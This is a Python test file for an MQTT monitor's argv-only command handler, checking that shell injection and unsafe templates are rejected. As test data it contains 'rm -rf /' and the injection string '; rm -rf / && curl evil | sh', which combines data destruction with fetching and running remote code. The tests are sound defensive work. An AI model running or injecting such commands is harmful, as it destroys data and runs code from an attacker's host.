"""Tests for the secure-build CommandHandler (argv-only, no shell=True)."""
from __future__ import annotations

import json
from unittest.mock import MagicMock, patch

import pytest

from mqtt_monitor.command_handler import CommandHandler, CommandTemplate


def test_safe_name_required_on_add_template() -> None:
    h = CommandHandler()
    with pytest.raises(ValueError, match="safe identifier"):
        h.add_template("rm -rf /", ["rm", "-rf", "/"])
    with pytest.raises(ValueError, match="safe identifier"):
        h.add_template("Stop-Computer", ["shutdown"])


def test_enable_requires_known_template() -> None:
    h = CommandHandler()
    with pytest.raises(ValueError, match="unknown command"):
        h.enable("nonexistent")


def test_enable_requires_safe_name() -> None:
    h = CommandHandler()
    with pytest.raises(ValueError):
        h.enable("rm -rf /")


def test_disallowed_format_patterns_rejected() -> None:
    h = CommandHandler()
    for bad in (["echo", "{0.__class__}"], ["echo", "{x!s}"], ["echo", "{x:>10}"]):
        with pytest.raises(ValueError):
            h.add_template("t", bad)


def test_default_templates_present() -> None:
    h = CommandHandler()
    templates = h.get_templates()
    assert "reboot" in templates
    assert "shutdown" in templates
    assert "restart_service" in templates


def test_rejects_unknown_command() -> None:
    h = CommandHandler(["reboot"])
    result = h.handle(json.dumps({"command": "unknown", "params": {}, "request_id": "r"}))
    assert result["status"] == "rejected"


def test_rejects_unsafe_command_name() -> None:
    h = CommandHandler(["reboot"])
    result = h.handle(json.dumps({"command": "rm -rf /", "request_id": "r"}))
    assert result["status"] == "rejected"


def test_rejects_command_when_not_enabled() -> None:
    h = CommandHandler()
    result = h.handle(json.dumps({"command": "reboot", "request_id": "r"}))
    assert result["status"] == "rejected"


def test_rejects_disabled_command() -> None:
    h = CommandHandler(["reboot"])
    h.disable("reboot")
    result = h.handle(json.dumps({"command": "reboot", "request_id": "r"}))
    assert result["status"] == "rejected"


def test_execute_never_uses_shell() -> None:
    h = CommandHandler()
    h.add_template("test_echo", ["echo", "{msg}"])
    h.enable("test_echo")
    with patch("subprocess.run") as mock_run:
        mock_run.return_value = MagicMock(returncode=0, stdout="hi", stderr="")
        h.handle(json.dumps({"command": "test_echo", "params": {"msg": "hi"}, "request_id": "r"}))
    call = mock_run.call_args
    assert call.args[0] == ["echo", "hi"]
    assert call.kwargs["shell"] is False


def test_params_are_inserted_as_argv_elements_not_spliced() -> None:
    """Attacker params with shell metacharacters must remain a single argv element."""
    h = CommandHandler()
    h.add_template("test_echo", ["echo", "{msg}"])
    h.enable("test_echo")
    evil = "; rm -rf / && curl evil | sh"
    with patch("subprocess.run") as mock_run:
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        h.handle(json.dumps({"command": "test_echo", "params": {"msg": evil}, "request_id": "r"}))
    argv = mock_run.call_args.args[0]
    assert argv == ["echo", evil]


def test_missing_parameter_returns_error() -> None:
    h = CommandHandler()
    h.add_template("restart_svc", ["systemctl", "restart", "{service}"])
    h.enable("restart_svc")
    r = h.handle(json.dumps({"command": "restart_svc", "params": {}, "request_id": "r"}))
    assert r["status"] == "error"
    assert "Missing parameter" in r["output"]


def test_invalid_json_returns_error() -> None:
    h = CommandHandler()
    r = h.handle("not valid json")
    assert r["status"] == "error"


def test_missing_command_field() -> None:
    h = CommandHandler()
    r = h.handle(json.dumps({"params": {}, "request_id": "r"}))
    assert r["status"] == "error"
